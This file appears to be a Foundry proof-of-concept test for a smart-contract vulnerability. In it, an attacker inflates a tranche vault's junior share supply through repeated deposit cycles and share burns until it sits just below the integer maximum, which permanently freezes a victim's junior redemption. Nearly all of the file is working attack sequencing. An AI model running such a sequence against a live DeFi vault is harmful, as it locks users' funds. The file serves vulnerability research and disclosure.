// SPDX-License-Identifier: AGPL-3.0
pragma solidity 0.8.35;

import {Math} from "@openzeppelin/contracts/utils/math/Math.sol";
import {JuniorVpiSupplyOverflowFreezePoCTest} from "./JuniorVpiSupplyOverflowFreezePoC.sol";
import {TrancheVault} from "@plether/perps/TrancheVault.sol";

contract PocTest is JuniorVpiSupplyOverflowFreezePoCTest {
    address internal constant BURNER = address(0xB077);
    address internal constant INTERLOPER = address(0x1A7E);
    uint256 internal constant POST_WIPE_REVENUE = 110_604;
    uint256 internal constant AMPLIFICATION_STOP_DIVISOR = 5_000;

    function test_junior_share_supply_overflow_freezes_redemptions_ExactRawSupplyTerminalStatePermanentlyFreezesJuniorRedemption() public {
        _setSeniorCapacity(40_000_000e6, 8000);
        uint256 seniorRedeem = _seniorRedeem();
        _mature(seniorRedeem);
        _couponWipeJunior();

        uint256 highWaterMark = pool.seniorHighWaterMark();
        uint256 deficit = highWaterMark > pool.seniorPrincipal() ? highWaterMark - pool.seniorPrincipal() : 0;
        uint256 recovery = _seniorRedeem();
        _mature(recovery);
        _recover(deficit + 10e6);
        _settleFresh();

        uint256 requestId = _juniorDeposit(AMPLIFIER, DEPOSIT);
        _seniorRedeem();
        _mature(requestId);
        _warpCouponPast(pool.juniorPrincipal());
        _settleFresh();

        _fundTrader(CYCLER, 150e6);
        uint256 cycles;
        uint256 capacityExit;
        while (juniorVault.totalSupply() <= type(uint256).max / AMPLIFICATION_STOP_DIVISOR) {
            _mature(requestId);
            _cycleRevenue();
            _settleFresh();
            vm.prank(AMPLIFIER);
            juniorVault.claimDeposit(requestId, DEPOSIT, AMPLIFIER, AMPLIFIER);
            cycles++;
            emit log_named_uint("candidate cycle", cycles);
            emit log_named_uint("candidate supply", juniorVault.totalSupply());
            assertLe(cycles, 80);
            if (juniorVault.totalSupply() <= type(uint256).max / AMPLIFICATION_STOP_DIVISOR) {
                requestId = _juniorDeposit(AMPLIFIER, DEPOSIT);
                uint256 projectedNextSupply =
                    _postDepositSupply(juniorVault.totalSupply(), POST_WIPE_REVENUE, DEPOSIT);
                if (projectedNextSupply > type(uint256).max / AMPLIFICATION_STOP_DIVISOR) {
                    uint256 capacityExitShares = seniorVault.maxRequestRedeem(address(this));
                    capacityExit = seniorVault.requestRedeem(capacityExitShares, address(this), address(this));
                    assertEq(capacityExit, requestId);
                }
            }
        }

        assertGt(capacityExit, 0);
        assertLt(pool.seniorPrincipal(), 2e6);

        uint256 supplyBeforeBurn = juniorVault.totalSupply();
        uint256 principalBeforeBurn = pool.juniorPrincipal();
        assertGt(principalBeforeBurn, 9e6);
        emit log_named_uint("candidate supply before burn", supplyBeforeBurn);
        emit log_named_uint("candidate principal before burn", principalBeforeBurn);

        (uint256 staleBurnShares, uint256 staleTerminalDepositAssets,) =
            _calibrateTerminalTuning(supplyBeforeBurn, principalBeforeBurn);
        uint256 interveningDeposit = _juniorDeposit(INTERLOPER, 1e6);
        _mature(interveningDeposit);
        _settleFresh();
        assertEq(juniorVault.claimableDepositRequest(interveningDeposit, INTERLOPER), 1e6);

        supplyBeforeBurn = juniorVault.totalSupply();
        principalBeforeBurn = pool.juniorPrincipal();
        (uint256 burnShares, uint256 terminalDepositAssets, uint256 targetSupply) =
            _calibrateTerminalTuning(supplyBeforeBurn, principalBeforeBurn);
        assertTrue(burnShares != staleBurnShares || terminalDepositAssets != staleTerminalDepositAssets);
        assertGt(burnShares, 0);
        assertLe(burnShares, juniorVault.balanceOf(AMPLIFIER));
        emit log_named_decimal_uint("candidate terminal aggregate deposit", terminalDepositAssets, 6);

        uint256 transferTime = juniorVault.lastDepositTime(AMPLIFIER) + juniorVault.DEPOSIT_COOLDOWN();
        if (transferTime < block.timestamp) transferTime = block.timestamp;
        vm.warp(transferTime);
        vm.prank(AMPLIFIER);
        juniorVault.transfer(BURNER, burnShares);
        uint256 requestTime = juniorVault.lastDepositTime(BURNER) + juniorVault.DEPOSIT_COOLDOWN();
        if (requestTime < block.timestamp) requestTime = block.timestamp;
        vm.warp(requestTime);
        vm.prank(BURNER);
        uint256 burnRequest = juniorVault.requestRedeem(burnShares, BURNER, BURNER);
        _mature(burnRequest);
        _settleFresh();
        assertEq(juniorVault.totalSupply(), supplyBeforeBurn - burnShares);
        assertGt(pool.juniorPrincipal(), 0);

        uint256 victimDepositAssets = terminalDepositAssets - 1e6;
        uint256 victimDeposit = _juniorDeposit(VICTIM, victimDepositAssets);
        uint256 terminalDeposit = _juniorDeposit(AMPLIFIER, 1e6);
        assertEq(victimDeposit, terminalDeposit);
        _mature(terminalDeposit);
        (, uint256 projectedJuniorPrincipal) = pool.getPendingDepositTrancheState();
        assertGt(projectedJuniorPrincipal, 0);

        _settleFresh();
        uint256 terminalSupply = juniorVault.totalSupply();
        assertEq(terminalSupply, targetSupply);
        assertGt(terminalSupply, type(uint256).max - TERMINAL_BASIN_WIDTH);
        assertLe(terminalSupply, type(uint256).max);
        assertEq(type(uint256).max - terminalSupply, 826);

        assertEq(juniorVault.claimableDepositRequest(victimDeposit, VICTIM), victimDepositAssets);
        vm.prank(VICTIM);
        uint256 victimShares = juniorVault.claimDeposit(victimDeposit, victimDepositAssets, VICTIM, VICTIM);
        assertGt(victimShares, 0);
        assertEq(juniorVault.balanceOf(VICTIM), victimShares);

        assertEq(juniorVault.claimableDepositRequest(terminalDeposit, AMPLIFIER), 1e6);
        uint256 supplyBeforeAllocationDust = juniorVault.totalSupply();
        vm.prank(AMPLIFIER);
        uint256 attackerTerminalShares =
            juniorVault.claimDeposit(terminalDeposit, 1e6, AMPLIFIER, AMPLIFIER);
        assertGt(attackerTerminalShares, 0);
        assertEq(supplyBeforeAllocationDust - juniorVault.totalSupply(), 1);
        assertEq(type(uint256).max - juniorVault.totalSupply(), 827);

        vm.warp(juniorVault.lastDepositTime(VICTIM) + juniorVault.DEPOSIT_COOLDOWN());
        bytes memory arithmeticPanic = abi.encodeWithSignature("Panic(uint256)", 0x11);
        (bool quotedOk, bytes memory quoteError) =
            address(juniorVault).call(abi.encodeCall(juniorVault.estimateRedeemAssets, (victimShares)));
        assertFalse(quotedOk);
        assertEq(quoteError, arithmeticPanic);

        vm.prank(VICTIM);
        (bool requested, bytes memory requestError) = address(juniorVault).call(
            abi.encodeCall(juniorVault.requestRedeem, (victimShares, VICTIM, VICTIM))
        );
        assertFalse(requested);
        assertEq(requestError, arithmeticPanic);

        assertEq(juniorVault.balanceOf(VICTIM), victimShares);

        vm.warp(block.timestamp + 365 days);
        vm.prank(VICTIM);
        (requested, requestError) = address(juniorVault).call(
            abi.encodeCall(juniorVault.requestRedeem, (victimShares, VICTIM, VICTIM))
        );
        assertFalse(requested);
        assertEq(requestError, arithmeticPanic);
        assertEq(juniorVault.balanceOf(VICTIM), victimShares);

        emit log_named_uint("amplification cycles", cycles);
        emit log_named_uint("burn shares", burnShares);
        emit log_named_decimal_uint("terminal aggregate deposit", terminalDepositAssets, 6);
        emit log_named_uint("terminal Junior supply", terminalSupply);
        emit log_named_decimal_uint("victim deposit permanently frozen", victimDepositAssets, 6);
        emit log_named_decimal_uint("recoverable Senior exit", seniorVault.claimableRedeemAssets(capacityExit, address(this)), 6);
        emit log_named_decimal_uint("cycler remainder", clearinghouse.getAccountAssetBuckets(CYCLER).freeSettlementAssets, 6);
    }

    function _calibrateTerminalTuning(
        uint256 supply,
        uint256 principal
    ) internal view returns (uint256 burnShares, uint256 depositAssets, uint256 targetSupply) {
        uint256 burnRequestTime = juniorVault.lastDepositTime(AMPLIFIER) + juniorVault.DEPOSIT_COOLDOWN();
        if (burnRequestTime < block.timestamp) burnRequestTime = block.timestamp;
        uint256 burnRequestEpoch = burnRequestTime / pool.LP_EPOCH_DURATION();
        uint256 imminentEpoch = burnRequestEpoch + 1;
        uint256 burnMaturity = burnRequestTime
                >= pool.lpEpochStart(imminentEpoch) - juniorVault.LP_REQUEST_CUTOFF_DURATION()
            ? imminentEpoch + 1
            : imminentEpoch;
        uint256 elapsedToBurn = pool.lpEpochStart(burnMaturity) - pool.lastSeniorCouponCheckpointTime();
        uint256 couponAtBurn = Math.mulDiv(
            pool.seniorPrincipal(), pool.seniorRateBps() * elapsedToBurn, 10_000 * 365 days
        );
        uint256 principalAtBurn = principal - couponAtBurn;
        uint256 seniorAtBurn = pool.seniorPrincipal() + couponAtBurn;
        uint256 couponBeforeTerminalDeposit =
            Math.mulDiv(seniorAtBurn, pool.seniorRateBps() * 1 hours, 10_000 * 365 days);
        return _findTerminalTuning(supply, principalAtBurn, couponBeforeTerminalDeposit);
    }

}
